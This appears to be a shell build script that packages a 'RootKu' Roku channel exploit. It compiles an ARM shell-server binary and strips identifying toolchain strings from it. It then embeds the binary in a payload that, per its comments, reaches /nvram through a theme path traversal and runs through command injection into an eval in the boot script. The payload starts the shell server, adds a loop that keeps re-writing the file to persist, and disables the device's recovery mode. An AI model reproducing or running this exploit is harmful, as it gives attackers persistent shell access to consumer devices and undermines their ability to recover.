#!/bin/sh
# Build the RootKu channel package (rootku.zip).
# Requires: zig (to compile rs.c) — if absent, the prebuilt ./rs is reused.
# Run from anywhere: sh build_rootku.sh
set -e
cd "$(dirname "$0")"

if command -v zig >/dev/null 2>&1; then
  zig cc -target arm-linux-musleabi -nostdlib -static -Os -fno-ident -Wl,-e,_start -o rs rs.c
  # blank the .comment section so no toolchain strings ship in the binary
  python3 - <<'PY'
import struct
p="rs"; d=bytearray(open(p,"rb").read())
e_shoff,=struct.unpack_from("<I",d,32); e_shentsize,e_shnum,e_shstrndx=struct.unpack_from("<HHH",d,46)
secs=[struct.unpack_from("<IIIIIIIIII",d,e_shoff+i*e_shentsize) for i in range(e_shnum)]
shstr=secs[e_shstrndx][4]
for s in secs:
    if d[shstr+s[0]:d.index(b"\0",shstr+s[0])]==b".comment":
        d[s[4]:s[4]+s[5]]=b"\0"*s[5]
open(p,"wb").write(d)
PY
fi

B64=$(base64 < rs | tr -d '\n')

# Payload written into /nvram/bootloop_recovery.cfg via the theme path traversal.
# Boot script: safe_mode_util.sh -> params() -> eval "BootLoopCount=0$(...)"
# - decodes the embedded ARM shell server (rs) to /tmp (tmpfs, exec) and runs it
# - starts a 10s keepalive loop that restores this same file after the
#   Roku recovery-config writer overwrites it with defaults
printf 'BootLoopCount=0$(echo %s|base64 -d >/tmp/rs;chmod 755 /tmp/rs;/tmp/rs >/dev/null 2>&1 & cp /nvram/bootloop_recovery.cfg /tmp/rc.bak; (while true; do cmp -s /tmp/rc.bak /nvram/bootloop_recovery.cfg || cp /tmp/rc.bak /nvram/bootloop_recovery.cfg; sleep 10; done) >/dev/null 2>&1 &)\nRescueUI_BootLoopThreshold=0\nRescueUI_RecoveryEnabled=false\nWDBootCount=0\n' "$B64" > assets/second

rm -f rootku.zip
zip -rq -X rootku.zip manifest theme.xml source components assets
echo "built $(pwd)/rootku.zip ($(wc -c < rootku.zip) bytes)"
